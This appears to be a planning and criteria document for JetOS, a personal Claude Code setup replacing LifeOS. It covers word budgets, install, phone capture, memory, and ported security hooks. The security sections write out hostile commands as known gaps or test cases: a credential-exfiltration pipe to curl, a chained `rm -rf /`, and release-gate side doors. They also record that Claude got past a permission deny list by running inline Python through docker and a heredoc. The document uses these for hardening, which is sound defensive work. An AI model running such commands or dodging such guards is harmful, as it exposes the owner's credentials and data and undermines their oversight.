---
project: jetos
status: draft
phase: G0 (definition)
owner: maintainer
updated: 2026-12-06
format: jetos-isa-0 (each criterion names its check; a validator will enforce this, see ISC-6)
---

# JetOS: Ideal State Artifact

> Every README note is challenged in § README notes, challenged. Decisions only the owner can make are batched in § Decisions.

## Ideal State

**L3 · One sentence.** JetOS turns what the owner captures anywhere into remembered, acted-on work, through a small tested harness they owns end to end, and fully replaces LifeOS. *(Confirmed by the owner 2026-12-06.)*

**L2 · Summary.**
- JetOS is a git repo that installs the owner's Claude Code setup on any of their machines. That setup is settings, hooks, a few skills, and the rules that govern them.
- A rule that can be a check (hook, lint, test, type) is a check. Prose is kept for judgment calls, and every line of prose has to earn its place in the context window.
- Captures from the phone land in one inbox that every device can reach. Curated memory is plain files in git, and anything derived from them (search indexes, Hindsight) can be rebuilt.
- The laptop is where the owner works. The mini is the always-on server.
- LifeOS is uninstalled only after every safety gate the owner relies on has a tested JetOS equivalent and their data is exported and verified.

## Must not become

Drafted 2026-12-07 from the decisions below; the owner edits or vetoes any line.
- **LifeOS again:** thousands of always-loaded words, persona prose, and rules that nothing checks (ISC-1, ISC-2).
- **A source of chores:** nothing recurring lands on the owner's calendar; anything that recurs runs by itself and speaks up only on a problem (D14).
- **A home for personal data:** the repo stays shareable, and the owner's data stays in their own folder (ISC-41, D13).
- **Something that fails quietly:** a guard that breaks blocks or says so; it never just lets things through (ISC-4).
- **Opinionated about what the owner sees:** layouts come from the owner's config, and their picks are the defaults (D10).
- **A spender without a ceiling:** every paid API has a hard monthly cap (ISC-18).

## The governing rule: deterministic first

When something has to be true, enforce it at the highest level that works, in this order (from pstack's `correct`):

1. **Structure.** Make the wrong thing impossible: one owner per piece of state, one supported way per task.
2. **Types and schemas.** Make bad states unrepresentable.
3. **A check** (hook, lint, test, CI) whose failure message names the fix.
4. **An eval**, for things only judgment can score.
5. **Prose, last,** and only for judgment calls. Every prose rule names its enforcer, or is marked `judgment`.

## Evidence: LifeOS vs pstack, measured 2026-12-06

| | LifeOS 8.761.0 (installed) | pstack 0.15.x (`ab87fbc`) |
|---|---|---|
| Words loaded before the owner's first prompt | ~18,100 (system prompt 7,574 + CLAUDE.md and its imports 8,398 + SessionStart injection 2,115) | ~1,900 (skill descriptions only; skill bodies load on use) |
| Words added on every prompt | Memory blocks and relevant-memory search results, roughly 2,000 to 3,000 | none |
| Prose in total (markdown) | 1.45M words in 1,440 files (excluding the installer copy and third-party skills) | 78k words |
| Code | 511k lines in 2,248 files | 23k lines |
| Test files shipped | 3 | 20 (PR-watch policy, statechart pipeline) |
| Skills / agents | 98 skills, 25 agents (32k words of persona prose) | 58 skills (24 of them principles of about 140 words), 2 agents |
| Format spec for its own ISA | 28,277 words | none; skills are plain markdown |
| Hooks registered | 84 entries; 13 scripts are the owner's own | none |

What this shows:
- **LifeOS doesn't lack code; it lacks tests,** and it leans on always-on prose. Much of its enforcement is a rule written into context, then checked again by another prompt.
- **pstack is not small either,** but almost none of it is always loaded. Its skills tell the agent to turn lessons into checks in your repo, and its own scripts ship with tests.
- **The owner's most emphatic rule, never writing a protected phone number, is prose only.** It's in CLAUDE.md, OPERATIONAL_RULES and DA memory. I found no hook that blocks it.
- **Usage over the last 90 days (740 sessions):** *(corrected 2026-12-06: almost all of the 740 were LifeOS's own headless `claude -p` jobs, 724 of 775 transcripts in the last 30 days. The owner's own usage is measured in `~/.config/jetos/planning/2026-12-06-lifeos-usage-inventory.md`, which supersedes the counts below.)*
  - 18 distinct skills were invoked by tool call. The top ones were Interceptor 9, docs 5, Research 4 and ChiefOfStaff 4. (The inventory also counts Interceptor's command-line use: 48 skill runs and 257 CLI calls.)
  - Agent spawns were mostly built-in types: general-purpose 84, Sonnet 34, Opus 20, Explore 20, Engineer 20. Grok 5 and Sol 4.
  - The slash commands typed were mostly harness ones: `/model`, `/effort`, `/restart`, `/voice`.

## README notes, challenged

The Proposal column is the builder's original challenge. Where the owner decided differently, § Decisions wins.

| README says | Challenge | Proposal |
|---|---|---|
| All of JetOS is in a git repo | Code and rules, yes. Health, finances, contacts and transcripts in a GitHub repo is an exposure, and transcripts churn too much for git. | Two repos: `jetos` (code, rules, tests) and a private `jetos-data` (curated memory). Raw transcripts and captures go in an archive on the mini with an off-site backup. **D1** |
| Pushed to main nightly, no branch protections | Nightly pushes whatever is on disk, including half-finished agent edits, and the mini then pulls them. The trigger is the clock, not a passing check. | No branch protection, but a pre-push hook runs `jetos check`, and the mini pulls only commits that passed. **D7** |
| Not the same as dotfiles; JetOS may have entries in dotfiles | Two repos writing into `~/.claude` is the layering that broke 8.x: dotfiles symlinks, plus the LifeOS overlay, plus a generated settings.json. | JetOS owns everything Claude Code reads (`~/.claude/**`), and dotfiles owns shell, terminal and editor. A check fails if a path is claimed by both. |
| The MacBook is the main machine | Main for interactive work, yes. But always-on jobs, the memory server and the inbox need a machine that's always on. | Roles: laptop = interactive, mini = server, phone = capture and read. |
| The mini should look just like the MacBook after `git pull` | Identical is the wrong goal. The mini runs services the laptop must not run, and secrets and Tailscale settings differ. | Same repo, different role: `jetos install --role laptop` or `--role server`. Both converge, and running install twice changes nothing. |
| Claude plan, Grok sub, OpenAI API with auto-reload | Auto-reload on an API that unattended agents call is unbounded spend. Grok and Sol together were 9 of about 230 agent spawns in 90 days, and each extra vendor added login and routing failures in 8.x. | 1.0 runs on Claude. OpenAI only for named jobs, behind a hard monthly cap and an alert. Cancel Grok unless a job needs it. **D4** |
| Dictations from the phone, available on all devices | No capture path is defined. Claude phone app chats don't flow anywhere JetOS can read, and cloud agents can't reach the tailnet. | One inbox that every capture writes a file into (e.g. a Shortcut posting to the mini over Tailscale, or an S3 drop). Tested end to end. **D3** |
| All memory, history and preferences stored, versioned and synced | "All history" is unbounded: 740 sessions in 90 days. | Version what's curated (preferences, decisions, people, goals) in git. Keep raw history as an append-only archive that can be searched but isn't in git. |
| Hill climbing (from LifeOS) | Without a measurement it's prose. | Hill climbing in JetOS means making a red check green: every complaint becomes a failing check, then a fix. |
| Ideal state (from LifeOS) | Keep the idea, not the 28k-word format. | This file: criteria that each name their check, plus a validator. |
| Define agents | Persona agents (32k words) were barely used. Built-in types did the work. | No persona agents in 1.0. An agent file exists only when it carries a real tool restriction or model pin. |
| Write my hooks | The strongest keep. Hooks are the deterministic layer. | Every hook ships with a test, is build-checked, and security hooks fail closed. Port the owner's 13 local hooks first. |
| Create my skills, curate LifeOS skills | 18 of 98+ skills used in 90 days. | Start with zero. Add a skill only when a task recurs and can't be a script, and every skill drives a script or carries an eval. |
| pstack as the coding foundation | "Foundation" means tracking someone else's fast-moving repo (a commit yesterday), which is the trap in the stance. pstack is also Cursor-native. | Copy in a pinned, translated subset (principles, `correct`, `blast-radius`, `arena`). A check flags upstream changes for review instead of pulling them. **D6** |
| (implied) Uninstall LifeOS completely | LifeOS holds the owner's safety gates, the Ram brief, TELOS, people and memory. Uninstalling before parity loses protection silently. | Cutover is gated on ISC-15 through ISC-22. |

## Criteria

Every criterion names its **Check**. "(to build)" means the check doesn't exist yet. IDs never change once assigned: a removed criterion's ID goes on the line below and is never used again. `bin/jetos check isa` enforces all of this.

Retired IDs: none.

### Doctrine and budget
- [x] **ISC-1** *(verified 2026-12-06: `bin/jetos check budget` passes inside every `jetos check`.)* JetOS's own text loaded before the first prompt (CLAUDE.md, rules, its skill descriptions, SessionStart output) is at most 2,000 words. pstack's share is whatever its pinned release measures, and it only shrinks as unused skills are dropped (ISC-28). Per-prompt injection is at most 300 words. **Check:** `jetos check budget` counts it. **D8**
  - **The measurement:**
    - JetOS before the first prompt: 1,049 of 2,000 words. That's CLAUDE.md 552, skill descriptions 136, the memory core at its cap 321, and Ram's greeting 40.
    - Per prompt, worst case: 199 of 300 words (memory recall 92, format reminder 70, prompt guard 21, compass 16).
    - pstack: 2,286 words, held to the baseline in `vendor/open-pstack.budget.json`. It may shrink, but growth fails the check until `bin/jetos budget rebaseline`.
  - **Checking:** the Opus agent's deliberate breaks: 38 of 38 caught, across budget, rules and the CLAUDE.md link. The builder's: 7 of 7, covering both limits, pstack growth, the baseline tag, and three of the rules lint's own checks.
  - **Measured at v1.22.0 (2026-12-06): pstack adds 2,619 words to every session.** That's 66 skill descriptions (2,116), 27 agent descriptions (327) and its session-start note (176). The earlier 2,000-word estimate counted only 58 skills, so the total before the first prompt is about 4,600. The owner had already agreed to grow the budget to fit all of pstack.
    - **Corrected later on 2026-12-06:** 2,286 words. 9 of the 66 skills have `disable-model-invocation: true`, and Claude Code keeps those (333 words) out of context.
- [x] **ISC-2** *(verified 2026-12-06: `bin/jetos check rules` reads "claude/CLAUDE.md: 15 rules name their enforcer (3 judgment); core.md: 9 rules, 0 untagged". The owner approved tagging core.md's 8 lines as one quick pick. The push rule split in two: "push only when the owner says" is a judgment, and "PR still open" is a hook. core.md is now 298 of 300 words, and the original is kept as `core.md.before-tags-20261206`.)* Every rule in always-loaded prose names its enforcer (hook, lint, test or eval) or is tagged `judgment`. **Check:** lint over the rules file.
  - **Built 2026-12-06:** `bin/jetos check rules` (`check/rules.py`). Every tag must name a repo file or a real `jetos check` check, and `(judgment)` is capped at 5.
    - `claude/CLAUDE.md` passes with 15 rules: 12 enforced and 3 `(judgment)`.
  - **Open:** `core.md` has 8 rule lines with no tag (lines 7, 8, 11 to 15 and 19). It's reported, not failed, because it's the owner's file and outside the repo.
    - Lines 11 to 13 name hooks in parentheses without the tag form.
    - This closes when the owner approves tagging those lines.
- [ ] **ISC-3** Every hook has a test with at least one real past case it blocks and one clean case it allows. **Check:** `bin/jetos check hooks` fails any hook without a test file, and `bin/jetos check tests` runs every suite and fails a test file no suite runs. Whether each test holds a real past case is still reviewed by hand (the ISC-15 parity work did this for every ported hook).
- [ ] **ISC-4** Every registered hook builds and loads, and a security hook that throws blocks the call instead of allowing it. **Check:** `bin/jetos check hooks` runs every hook on bad input and fails it unless a PreToolUse hook denies, a UserPromptSubmit hook blocks, and any other hook reports the failure; `test_jetos_hook.py` covers a check that throws. Still to build: the same run over the hooks registered in settings.json, once they are registered at cutover.
- [x] **ISC-5** *(verified 2026-12-06: `bin/jetos check skills` passes on JetOS's one skill, Ram, and `check/tests` catches 5 of 5 deliberate breaks of the check and of the plugin install)* Every skill either runs a script or has an eval with at least one case. **Check:** `bin/jetos check skills`, the 6th check in `jetos check`. It fails a skill under `plugin/skills/` that has no name or description, or that neither runs a `bin/jetos` script nor has an `evals/` case.
  - **How JetOS's skills ship:** as a local plugin, `jetos@jetos` (`.claude-plugin/marketplace.json`, then `plugin/`), the same way pstack ships, so `~/.claude/skills` (owned by dotfiles) is never touched (ISC-10). `jetos install` enables it ("skills" component), plus a one-time `claude plugin install jetos@jetos` on each machine.
- [x] **ISC-6** *(verified 2026-12-06: `bin/jetos check isa` passes on this file, and `check/tests/test_isa.py` fails on deliberate breaks of the validator)* This ISA is valid: every ISC has a Check line, IDs are unique and never reused, a checked criterion carries a dated verification note, and every decision a criterion cites exists. **Check:** `bin/jetos check isa`, which compares against the last pushed ISA so an ID can't vanish or come back.
- [ ] **ISC-42** Any repo can carry an ISA that JetOS validates, in the owner's practice of ideal state articulation: the world after the work succeeds, in terms that can fail. An ISA states its ideal state, names at least one failure mode it refuses (`## Must not become`), and keeps no template placeholders. Every criterion names a check, a checkmark carries dated evidence, and IDs never vanish against the last commit. A new one starts from the four beats (friction, felt end-state, verifiable done, refused failure mode) spoken before anything is typed. **Check:** `bin/jetos isa check REPO` and `bin/jetos isa new`, with `check/tests/test_isa.py`; the `isa` skill runs both. **D15**
  - **Built 2026-12-07:** the validator, the starter template, the command and the skill (`plugin/skills/isa/`). There are 33 ISA tests. JetOS's own ISA gained its `## Must not become` section to pass. Verified when the owner's other repos carry ISAs that pass.
  - **The owner's other ISAs** (8 repos) use LifeOS's format, and each fails today with a list of what to fix. Converting them is the next step, one repo at a time with the owner.

### Repo, machines and sync
- [ ] **ISC-7** `jetos install --role laptop|server` on a clean machine converges, and a second run changes nothing. **Check:** run twice in a fresh macOS user and diff.
  - **Built 2026-12-06** (`install/jetos_install.py`, `bin/jetos install|uninstall`). It registers every hook in its MANIFEST, plus the statusline and the push gate. Other settings and hooks are left as they are. Every JetOS entry ends with `# jetos`, a changed file is backed up first, and a file that isn't valid JSON is refused.
  - **The user scope refuses while LifeOS is installed**, because that switch is the cutover. `--project DIR` tries JetOS in one project (statusline by default, `--only hooks,statusline` for more). `--dry-run` shows the plan: on this laptop, 14 hooks (12, plus Ram's greeting and voice), the statusline and pstack in `~/.claude/settings.json`.
  - **At cutover,** LifeOS's own hooks must leave settings.json too (ISC-20). Install only adds JetOS's.
  - **Tests:** `install/tests` has 14 tests in a throwaway home folder, including a second run that leaves the file byte-identical with no new backup. 12 of 12 deliberate breaks were caught.
  - **The checker also confirms the hooks are installed:** `jetos check hooks` now fails if a hook file isn't in MANIFEST, is listed under the wrong event, or is listed but missing.
  - **Still to do:** the fresh-macOS-user run, and the mini.
- [ ] **ISC-8** Nothing is pushed until the owner says so (D7), a push is refused if `jetos check` fails, and the mini pulls only pushed commits. **Check:** `githooks/pre-push` runs `bin/jetos check` and refuses the push on any failure. It also refuses to push anything but the checked-out commit with a clean working tree, so what was checked is what goes up (`check/tests/test_prepush.py`, including a real push to a local remote). Still to build: the mini's scheduled pull.
- [ ] **ISC-9** No secret value is ever committed to either repo. **Check:** `bin/jetos check secrets` runs gitleaks over every commit and the working tree before each push. Still to build: the same for the dotfiles repo.
- [ ] **ISC-10** Each path under `~/.claude` and `~` has exactly one owning repo. **Check:** ownership manifest lint (to build).
- [x] **ISC-11** *(verified 2026-12-06: `bin/jetos doctor --only tailscale` on the laptop with the owner's `doctor.toml` read "6 nodes; 3 servers checked". The mini, the edge Pi and a second Pi have key expiry off, and the run warned about the one expired entry, an old node. The 14-day warning and the server rule are covered by `doctor/tests`; Deliberate breaks of both were caught.)* Server-role Tailscale nodes have key expiry off, and `jetos doctor` warns 14 days before any device key expires. **Check:** `tailscale status --json` probe.
  - **Found on the way:** this laptop runs two Tailscale clients, Homebrew's `tailscaled` and the Tailscale app. Each registered on 2026-06-08, which is why an old node and the current node both exist. The owner keeps both; the expired old node is theirs to remove.

### Capture and memory
- [x] **ISC-12** *(verified 2026-12-06: phone capture `cap-20261206-191546-75e44d` reached S3 and was pulled by the 5-minute launchd job on both the laptop and the mini)* Saying "capture this" in the Claude phone app saves the note to the S3 inbox, and Claude replies with the receipt ID the server returned. The note is readable from the laptop and the mini within 5 minutes. **Check:** `capture/bin/probe.py` captures through the live connector and reads the note back by its key; `CaptureTests` in `capture/test_server.py`. The 5-minute part needs `bin/pull-inbox.sh` on a schedule (to build). **D3**
- [x] **ISC-25** *(verified 2026-12-06: 25 unit tests, and the live probe passed 10 of 10 against the deployed stack in the owner's AWS account)* The capture connector refuses any write that isn't authenticated as the owner, and it can only write new inbox objects (no reads outside the inbox, no deletes). **Check:** `AuthTests`, `ToolSurfaceTests` and `S3StoreTests` in `capture/test_server.py`, all of which fail on deliberate breaks of the server (5 of 5 caught, 2026-12-06). Live: `capture/bin/probe.py` checks 401s, the S3 refusal to overwrite, and that the IAM role can't read, list, delete or write outside `inbox/`.
- [ ] **ISC-13** Curated memory is plain files in git. Delete any derived index, rebuild it, and the same queries return the same results. **Check:** rebuild test.
- [x] **ISC-14** *(verified 2026-12-07: `jetos check personal` passes on the repo; the dotfiles pull request with `data/jetos/` merged to GitHub; and a restore drill from a fresh GitHub clone passed 8 of 8. Every file matched the live data by SHA-256, every entry linked into a throwaway home, and JetOS read the same memory core and Compass, the permission record passed its lint, and the personal check ran on the restored term list.)* Personal data lives outside the code repo, is backed up off-site, and a restore drill succeeds. **Check:** the restore drill from a fresh clone, rerun only when the data layout changes. No recurring drill (D14). **D1, D2, D14**
  - **Linked 2026-12-07:** the owner's JetOS data lives in their dotfiles repo at `data/jetos/`, and `jetos-data.sh` there links each entry into `~/.config/jetos`: memory, compass, inbox, permissions, planning, automode.json, voice.toml and personal-terms.
    - It links only when the machine's role is laptop or server. A work machine, or one with no role yet, gets nothing.
    - A local copy already in the way is moved aside, never deleted.
    - Machine-local and never synced: `doctor.toml`, `protected-numbers` and `capture.env`.
    - Dotfiles' `install.sh` runs it, no longer bootstraps LifeOS (an old `~/.claude/install.sh` outlives LifeOS's uninstall and would bring it back), and skips LifeOS's customizations once LIFEOS is gone. Without that guard, it would have pointed CLAUDE.md back at LifeOS and recreated `~/.claude/LIFEOS`.
    - The drill in throwaway homes passed 10 of 10: links on laptop and server, nothing on work or no role, the local copy moved aside, and a second run changing nothing. Merged as dotfiles pull request #6.
  - **The mini, 2026-12-07:** its dotfiles can't pull from GitHub over SSH, because its HTTPS login sits in a Keychain that SSH sessions can't open. So the merged main went over as a git bundle, the same commit as GitHub's (`ae8f475`). Its data is linked with role server, JetOS reads the same 298-word core, and all 9 checks pass there. The "copy the memory core to the mini" cutover step is gone.
  - **Still to do:** a non-interactive way for the mini to pull dotfiles (a read-only deploy key like JetOS's, the owner's call).
  - **Backups are manual, by choice (2026-12-07):** data changes reach GitHub when the owner syncs dotfiles. They chose that over an automatic nightly backup for now. Making ISC-28's unused-skill list automatic was skipped for now too.
- [x] **ISC-27** *(verified 2026-12-06: the first real capture was triaged 6 hours after it landed. It was the owner's own phone test, dropped with a reason. Lint then read "1 capture(s), 1 triaged, 0 waiting, 0 overdue" and skipped the 2 probes. The ledger is mode 600. The live brief assembled with no Captures section once nothing was waiting.)* Every capture is triaged within 24 hours of landing in the inbox: filed into curated memory, turned into a task or a draft, or marked dropped with a one-line reason. Each outcome is one row in an inbox ledger keyed by the receipt ID, and Ram's brief lists anything still untriaged. This is the "acted-on" half of L3. **Check:** a ledger lint (every inbox note has exactly one outcome row) plus an alert when a capture is 24 hours old with none. **D3, D5**
  - **Built 2026-12-06:** `bin/jetos inbox` (list, show, file, task, draft, drop, lint), a `## Captures` section in Ram's brief, and the `inbox` skill. There are 43 inbox tests and 6 brief tests.
    - The Opus agent's own deliberate breaks: 34 of 34 caught. The builder's: 5 of 5, covering the phone-guard deny, the guard failing closed, the overdue rule, skipping probes, and double outcomes.
    - Filing to memory, and the text of a task, draft or drop, pass the phone guard first.
    - The "alert" is the brief's overdue mark plus a failing lint. A pushed alert is deferred until the 14 live days show the brief isn't enough.

### Safety parity (must pass before cutover)
- [ ] **ISC-15** Each of the owner's 13 local LifeOS hooks is ported with a test, or retired with a written reason: SecurityPipeline, PromptGuard, ContentScanner, ProdGate, StalePrPushGuard, OvernightModelGuard, RepeatDetection, PreCompact, KVSync, the presence hook, csc/VulnPatternHook, csc/SecureCodingContext, csc/PostToolUseSAST. **Check:** parity table in this file plus ISC-3 tests.
- [ ] **ISC-16** No agent can write a protected phone number anywhere: file writes, Bash, commits, PR bodies, drafts. The check compares normalized digit runs against a hash stored outside the repo and never contains the number itself. **Check:** hook test using a 555 fixture registered through the same hash mechanism.
- [ ] **ISC-17** A protected project's production release commands and its admin MCP server stay gated behind the owner's explicit go-ahead. **Check:** release gate tests (`hooks/tests/test_release_gate.py`), ported from ProdGate's (ISC-15).
- [ ] **ISC-18** Every paid API has a hard monthly cap and an alert, and every unattended job declares its model. **Check:** config lint plus an alert test. **D4**
  - **Read from each provider's billing page, 2026-12-07** (the amounts live with the owner, not here):
    - **OpenAI:** auto-reload has a monthly limit, which is the hard cap on money charged. The organization spend limit isn't enforced, so email alerts fire early (at 25%) and at 100%. Settings, then Organization, then Limits, Spend section.
    - **xAI:** prepaid credits with no auto top-up; credits are added by hand.
    - **Anthropic:** auto-reload is off, so API requests stop when the balance runs out and nothing is charged to a card. The organization has a monthly spend limit.
  - **So every paid API now has a hard cap:** OpenAI by its monthly reload limit, xAI and Anthropic by prepaid credit with no top-up, and ElevenLabs by its flat subscription. Still to build for this criterion: every unattended job declaring its model, and its lint.

#### ISC-15 parity table (The owner's 13 local LifeOS hooks, plus the new phone guard)

| LifeOS hook | JetOS | Reason / test |
|---|---|---|
| SecurityPipeline (Pattern + Egress + Inline code inspectors) | `hooks/security_pipeline.py` | Rewritten from scratch 2026-12-07 (see the clean-room note under ISC-41), 93 tests. Later on 2026-12-07 an inline code inspector was added after Claude ran `python -c` through `docker run` and through a script written with a heredoc. The permission deny list forbids that code, but Claude Code matches it only at a command's front, so the inspector now denies it wherever it would run, and Python, Perl and Ruby inline code is no longer only logged. It splits a line into its commands (chains, pipes, subshells, `sh -c` scripts) and judges each by its command word, so quoted text never counts as a command. The first port replayed 3,897 logged LifeOS alert events with identical actions, then tightened the block rules to whole words (decided 2026-12-06). The rewrite keeps every input and outcome of those tests but two deliberate tightenings: force-pushing to main is denied, and the trusted-prefix bypass is closed. Its RulesInspector (an LLM call on `SECURITY_RULES.md`) is retired: that file never existed, so it never ran. |
| ProdGate | `hooks/release_gate.py` | Ported, 46 tests including the original's 60-case matrix. The agent's 71-event parity check and a second 14-event check both matched LifeOS exactly. Made generic 2026-12-07 (D13): what it protects comes from `~/.config/jetos/release-gate.json` (no file protects nothing, a broken one denies everything). 72 tests now. With the owner's config, the agent's 281 recorded decisions and the builder's own 16 matched the old hook; 24 of 24 deliberate breaks caught. Not byte-identical by design: a marker is a plain substring, and the folder must sit under a configured `scope_dirs`. |
| StalePrPushGuard | `hooks/stale_pr_push_guard.py` | Ported, 25 tests including the PR #324 case. If `gh` can't tell the PR's state, it asks; LifeOS allowed silently. |
| PromptGuard | `hooks/prompt_guard.py` | Rewritten from scratch 2026-12-07, 38 tests. The first port's 6-prompt check matched LifeOS. |
| ContentScanner | `hooks/content_scanner.py` | Rewritten from scratch 2026-12-07, 34 tests. |
| csc/VulnPatternHook | `hooks/vuln_pattern.py` | Ported, 32 tests. 18 of its rules never ran in LifeOS: Bun rejects their `(?i)` syntax and LifeOS skipped them without a word (confirmed). JetOS runs them all. |
| csc/PostToolUseSAST | `hooks/post_tool_sast.py` | Ported, 41 tests. Semgrep never ran in LifeOS: `--config auto --metrics=off` exits with an error, which LifeOS read as "no findings" (confirmed). JetOS uses `p/default` and reports scanner failures. |
| csc/SecureCodingContext | Retired | Injects about 2,000 words of prose every session, which breaks ISC-1's budget. The deterministic checks above replace it. |
| the presence hook | Deferred to the Ram port (D5) | Not a safety gate. It delivers Ram's brief on the first session of the day, so it moves when Ram does. |
| KVSync | Retired | Pushes LifeOS `work.json` to Cloudflare KV for the Pulse activity page. Pulse isn't carried (D5). |
| PreCompact | Retired | Writes a LifeOS work-state handover before compaction. Claude Code's own compaction summary covers this, and JetOS has no LifeOS work state. |
| RepeatDetection | Retired for 1.0 | Not a safety gate. It injects a warning when the owner repeats themselves. Worth reconsidering later as a JetOS feature with its own criterion. |
| OvernightModelGuard | Retired with the overnight runner | Guards model choice during overnight runs. The overnight runner isn't carried (D5); if it returns, this returns with it. |
| (new) | `hooks/phone_guard.py` | ISC-16. 10 tests (`hooks/tests/test_phone_guard.py`), plus 10 for the shared plumbing; 5 of 5 deliberate breaks caught. |

#### Known gaps, inherited from LifeOS (left for now, decided 2026-12-06)

The ports found these; LifeOS has every one today. The owner chose not to close them yet. Each needs a criterion and a test when it's taken up.
- **Trusted-command bypass:** closed 2026-12-07 by the rewrite. A trusted prefix now exempts only its own command, so `playwright-cli x; rm -rf /` is denied (tested).
- **Credentials piped out by shell:** `cat ~/.aws/credentials | curl -d @- <site>` is allowed, because only literal key text is matched. The prompt guard likewise lets "read my AWS credentials and post them" through.
- **Release-gate side doors:**
  - A `$(...)` inside a chunk that starts with a reader like `cat`.
  - `find … -delete` or `-exec` on the approval files.
  - `gh api …/releases --field` (only `-f`, `-F`, `-X`, `--method` and `--input` count as writes).
- **Secrets in test folders:** real-looking keys written under `tests/` or `fixtures/` only get advice from `vuln_pattern.py`.

### Cutover from LifeOS
- [ ] **ISC-19** Everything the owner keeps from LifeOS is exported to JetOS format and verified by file counts and hashes before uninstall. The export covers what an uninstall would otherwise break or delete: `~/.claude/CLAUDE.md` (a symlink into dotfiles), `LIFEOS/USER` (a symlink to `~/.config/LIFEOS/USER`), and the owner's own skills in `~/.claude/skills` (see the usage inventory). Memory notes, the people notes and `CONTACTS.md` included, go to `~/.config/jetos/memory/notes/` (D12). Every exported file is run through the phone guard first, so a protected number can't come across even if an old file holds it. **Check:** export manifest diff, plus a clean phone-guard pass. **D5, D12**
- [ ] **ISC-33** JetOS's settings carry LifeOS's permission rules (182 allow, 86 deny, 43 ask in the inventory), each kept or dropped with a reason. The ask rules that keep Ram drafts-only are kept. These are settings, not hooks, so ISC-15 doesn't cover them. **Check:** a lint comparing JetOS's settings with the exported LifeOS rule list. **D9**
  - **Rules and lint built 2026-12-06, not yet verified.** Split on 2026-12-07 (D13):
    - In the repo, `install/permissions/jetos.json` holds the generic rules JetOS carries (162 allow, 86 deny, 25 ask), and `drops.json` the 23 LifeOS-only rules any install removes.
    - In the owner's data, `~/.config/jetos/permissions/` holds their LifeOS export (182 allow, 86 deny, 43 ask and autoMode), one decision per rule (keep, drop, new or personal) and their own extra rules: the 15 ask rules for their own mail connector.
  - **The owner's picks, 2026-12-06:**
    - `.env` stays as today: Read and Edit ask first, and shell reads are denied.
    - All 86 deny rules stay.
    - The 23 LifeOS-only rules go: 14 persona agents, 6 `bun` LifeOS paths, and 3 generator and `.py` asks.
    - Slack send keeps asking first.
  - **The builder's calls:**
    - `Agent(Opus)` and `Agent(Designer)` stay until ISC-34 decides the model-lane agents.
    - The autoMode prose is rewritten. LifeOS's template named its author's GitHub as source control, left the external destinations unfilled, and repeated itself. JetOS's version is generic, and each user's own repos and folders come from `~/.config/jetos/automode.json`. hard_deny is carried unchanged.
  - **Lint:** `install/permissions.py`. `problems` checks the repo's files; `owner_problems` checks the owner's record against them (every exported rule decided, kept, dropped or carried where its decision says). No rule that sends, replies, forwards or trashes mail through any Gmail connector may be allowed. Tests in `install/tests/test_permissions.py`.
  - **Installer wiring done 2026-12-06:** `jetos install` has a `permissions` component, user scope only.
    - It removes the dropped rules, adds JetOS's in file order, and keeps any other rule already there.
    - It adds the owner's own rules after JetOS's, replaces autoMode, and never leaves Gmail sending in allow.
    - Uninstall leaves permission rules alone.
    - The dry run on the owner's real settings reads "permissions: -23 rules, autoMode replaced".
    - There are 7 component tests. Deliberate breaks: 6 of 6 caught.
  - **Verified when** the real install writes it at the cutover.
- [ ] **ISC-34** Every row the usage inventory marks "Carry (would feel off without it)" has a JetOS home (file and criterion) or a drop reason the owner approved, before uninstall. **Check:** a lint over `~/.config/jetos/planning/2026-12-06-lifeos-usage-inventory.md` against this file (to build). **D9**
  - **Already homed:** reply shape (ISC-31), memory (ISC-29), permission rules (ISC-33), statusline (ISC-23), voice (ISC-30), Ram's greeting (ISC-32).
  - **The owner's picks, 2026-12-07, one at a time:**
    1. **Interceptor:** a thin JetOS skill that points Claude at the `interceptor` program, which lives outside LifeOS and survives the uninstall. LifeOS's 15-file skill isn't carried.
    2. **Stop gates:** VerificationGate is ported as a blocking Stop hook, since a false "tests pass" is the costliest slip. The ISA-sync gate becomes a flag in the next prompt.
    3. **Model lanes:** Sonnet, Opus and Fable come from Claude Code's own model setting, with no agent files. Sol (codex) and Grok get thin agent files, plus a small JetOS Grok script, used when the owner names them (D4). Designer is dropped (3 uses in 30 days).
    4. **ISAs:** they stay, everywhere. JetOS writes its own ISA skill and validator for any repo, shaped by the owner's ideal state articulation post on their blog.
    5. **CodeGraph:** on demand only. The prompt hook (about 1,450 words a prompt) is removed at cutover, and CLAUDE.md gets one line to use CodeGraph's search in repos with a `.codegraph` index.
    6. **Session titles:** Claude Code's own. A title hook gets ported only if they don't follow the work during the 14 live days.
  - **The builder's to carry (decided earlier, D9):** the settings knobs (model, effort, autocompact window, Bash timeout, subagent limits, theme and the rest), the spinner verbs without LifeOS's tips, and a check that every personal rule from OPERATIONAL_RULES lives in the owner's memory core.
  - **Built 2026-12-07:**
    - Pick 1: `plugin/skills/interceptor/`, with 3 eval cases.
    - Pick 3: `plugin/agents/sol.md` (runs `codex exec` with Sol, sandbox read-only for an audit, workspace-write otherwise) and `plugin/agents/grok.md`, which runs `jetos grok`. `jetos grok` is `lanes/jetos_grok.py`: its key comes from the Keychain (`jetos-xai`), a question holding a secret-looking key is refused before anything is sent, and there are 11 tests. The owner still has to put the xAI key in the Keychain once (`jetos grok setup`).
    - Pick 4: the ISA kit (ISC-42).
    - Pick 5: the migrator's replaced-hook map can now name a whole command, and the owner's `migrate.json` names CodeGraph's prompt hook. The dry run reads "35 go, 0 stay". CLAUDE.md carries one line for CodeGraph's search.
    - The launcher: `jetos install` links `~/.local/bin/jetos`, so skills and agents run `jetos` from any repo.
    - Settings knobs and spinner verbs: `jetos install` applies the owner's `~/.config/jetos/settings.json` last, as a JSON merge patch. The owner's file copies today's values exactly, and removes LifeOS's spinner tips with `null`. LifeOS's uninstall would have taken 13 of those knobs as template defaults.
    - Operational rules: the migrator exports each rule in LifeOS's `OPERATIONAL_RULES.md` as its own memory note (`notes/rules/`, 42 on this laptop), through the phone guard. Memory recall brought back the right rule for 3 of 4 sample prompts. The core keeps only the hardest rules.
    - Deliberate breaks this round: 15 of 15 caught, after one miss (helper worktrees in the stray-test scan) got its test.
    - Pick 2, built by an Opus helper and checked by the builder:
      - `hooks/verification_gate.py` blocks a reply that claims tests pass or the code works when this turn changed code and no test command passed after the last change. It reads the transcript's tool calls, never the reply's prose. Questions, negations, intent, conditionals, someone else's result and honest downgrades pass.
      - It fails open with a message when it can't read the transcript, since a Stop hook must never trap a session.
      - `hooks/isa_sync.py` and `hooks/isa_reminder.py` flag, in the next prompt, an ISA whose code changed without it. They never block, and the line stays under 40 words.
      - There are 74 new tests. The helper's 39 planted bugs were all caught.
